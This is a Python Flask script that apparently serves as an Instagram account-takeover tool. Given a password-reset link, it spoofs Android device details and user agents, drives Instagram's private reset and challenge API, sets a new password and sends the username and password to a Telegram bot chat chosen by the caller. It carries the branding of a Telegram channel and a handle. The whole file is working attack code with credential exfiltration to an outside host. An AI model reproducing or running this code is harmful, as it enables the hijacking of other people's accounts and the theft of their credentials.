import random
import string

MY_URL = "https://t.me/+8vclk_4i5-kyZjFl"

import uuid
from datetime import datetime
import requests
from flask import Flask, request, jsonify

app = Flask(__name__)

def send_telegram(bot_token, chat_id, text):
    url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {"chat_id": chat_id, "text": text}
    try:
        r = requests.post(url, data=payload, timeout=10)
        return r.json()
    except Exception as e:
        print("[-] Telegram send error:", e)
        return None

def generate_device_info():
    ANDROID_ID = f"android-{''.join(random.choices(string.hexdigits.lower(), k=16))}"
    USER_AGENT = f"Instagram 394.0.0.46.81 Android ({random.choice(['28/9','29/10','30/11','31/12'])}; {random.choice(['240dpi','320dpi','480dpi'])}; {random.choice(['720x1280','1080x1920','1440x2560'])}; {random.choice(['samsung','xiaomi','huawei','oneplus','google'])}; {random.choice(['SM-G975F','Mi-9T','P30-Pro','ONEPLUS-A6003','Pixel-4'])}; intel; en_US; {random.randint(100000000,999999999)})"
    WATERFALL_ID = str(uuid.uuid4())
    timestamp = int(datetime.now().timestamp())
    nums = ''.join([str(random.randint(1, 100)) for _ in range(4)])
    PASSWORD = f'#PWD_INSTAGRAM:0:{timestamp}:Random@{nums}'
    return ANDROID_ID, USER_AGENT, WATERFALL_ID, PASSWORD

def make_headers(mid="", user_agent=""):
    return {
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "X-Bloks-Version-Id": "e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd",
        "X-Mid": mid,
        "User-Agent": user_agent,
        "Content-Length": "9481"
    }

def id_user(user_id):
    try:
        url = f"https://i.instagram.com/api/v1/users/{user_id}/info/"
        headers = {"User-Agent": "Instagram 219.0.0.12.117 Android"}
        r = requests.get(url, headers=headers)
        try:
            return r.json()["user"]["username"]
        except:
            return "Unknown"
    except:
        return "Unknown"

def reset_instagram_password(reset_link):
    try:
        ANDROID_ID, USER_AGENT, WATERFALL_ID, PASSWORD = generate_device_info()
        uidb36 = reset_link.split("uidb36=")[1].split("&token=")[0]
        token = reset_link.split("&token=")[1].split(":")[0]

        url = "https://i.instagram.com/api/v1/accounts/password_reset/"
        data = {
            "source": "one_click_login_email",
            "uidb36": uidb36,
            "device_id": ANDROID_ID,
            "token": token,
            "waterfall_id": WATERFALL_ID
        }
        r = requests.post(url, headers=make_headers(user_agent=USER_AGENT), data=data)
        
        if "user_id" not in r.text:
            return {"success": False, "error": f"Error in reset request: {r.text}"}

        mid = r.headers.get("Ig-Set-X-Mid")
        resp_json = r.json()
        user_id = resp_json.get("user_id")
        cni = resp_json.get("cni")
        nonce_code = resp_json.get("nonce_code")
        challenge_context = resp_json.get("challenge_context")

        url2 = "https://i.instagram.com/api/v1/bloks/apps/com.instagram.challenge.navigation.take_challenge/"
        data2 = {
            "user_id": str(user_id),
            "cni": str(cni),
            "nonce_code": str(nonce_code),
            "bk_client_context": '{"bloks_version":"e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd","styles_id":"instagram"}',
            "challenge_context": str(challenge_context),
            "bloks_versioning_id": "e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd",
            "get_challenge": "true"
        }
        r2 = requests.post(url2, headers=make_headers(mid, USER_AGENT), data=data2).text
        
        challenge_context_final = r2.replace('\\', '').split(f'(bk.action.i64.Const, {cni}), "')[1].split('", (bk.action.bool.Const, false)))')[0]

        data3 = {
            "is_caa": "False",
            "source": "",
            "uidb36": "",
            "error_state": {"type_name":"str","index":0,"state_id":1048583541},
            "afv": "",
            "cni": str(cni),
            "token": "",
            "has_follow_up_screens": "0",
            "bk_client_context": {"bloks_version":"e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd","styles_id":"instagram"},
            "challenge_context": challenge_context_final,
            "bloks_versioning_id": "e061cacfa956f06869fc2b678270bef1583d2480bf51f508321e64cfb5cc12bd",
            "enc_new_password1": PASSWORD,
            "enc_new_password2": PASSWORD
        }
        
        requests.post(url2, headers=make_headers(mid, USER_AGENT), data=data3)
        new_password = PASSWORD.split(":")[-1]
        
        return {
            "success": True,
            "password": new_password,
            "user_id": user_id
        }
    except Exception as e:
        return {"success": False, "error": str(e)}

@app.route('/api/reset', methods=['GET', 'POST'])
def handle_reset():
    # Supports both GET (query parameters) and POST (JSON body)
    if request.method == 'POST':
        data = request.json or {}
        chat_id = data.get('chat_id')
        bot_token = data.get('bot_token')
        reset_link = data.get('reset_link')
    else:
        chat_id = request.args.get('chat_id')
        bot_token = request.args.get('bot_token')
        
        # FIX: Extract the raw unbroken string from the URL to bypass the '&' issue
        raw_query = request.query_string.decode('utf-8')
        if "reset_link=" in raw_query:
            # This captures everything after 'reset_link=' exactly as you pasted it
            reset_link = raw_query.split("reset_link=")[1]
        else:
            reset_link = None

    # Validate required fields
    if not all([chat_id, bot_token, reset_link]):
        return jsonify({"success": False, "error": "Missing required parameters: chat_id, bot_token, reset_link"}), 400

    # Execute the reset logic
    result = reset_instagram_password(reset_link)
    
    if result.get("success"):
        user_id = result.get("user_id")
        new_password = result.get("password")
        username = id_user(user_id)
        
        msg = f'''
╔   ─────━ ░ Seika░ ━─────   ╗
⌦ [ info rest ] 

[+] Username: {username}
[+] Password: {new_password}

◢─────━ ░Lynx░━──────◣
❝ By @SeikaxLynx | {MY_URL} ❞
'''
        # Send to Telegram
        send_telegram(bot_token, chat_id, msg)
        
        return jsonify({
            "success": True, 
            "message": "Reset processed and sent to Telegram.",
            "data": {
                "username": username,
                "password": new_password
            }
        }), 200
    else:
        # Now it will show the exact error if it fails
        return jsonify({
            "success": False, 
            "error": result.get("error", "Failed to process reset link.")
        }), 400


if __name__ == "__main__":
    # Run the app on port 5000
    app.run(host="0.0.0.0", port=5000, debug=True)
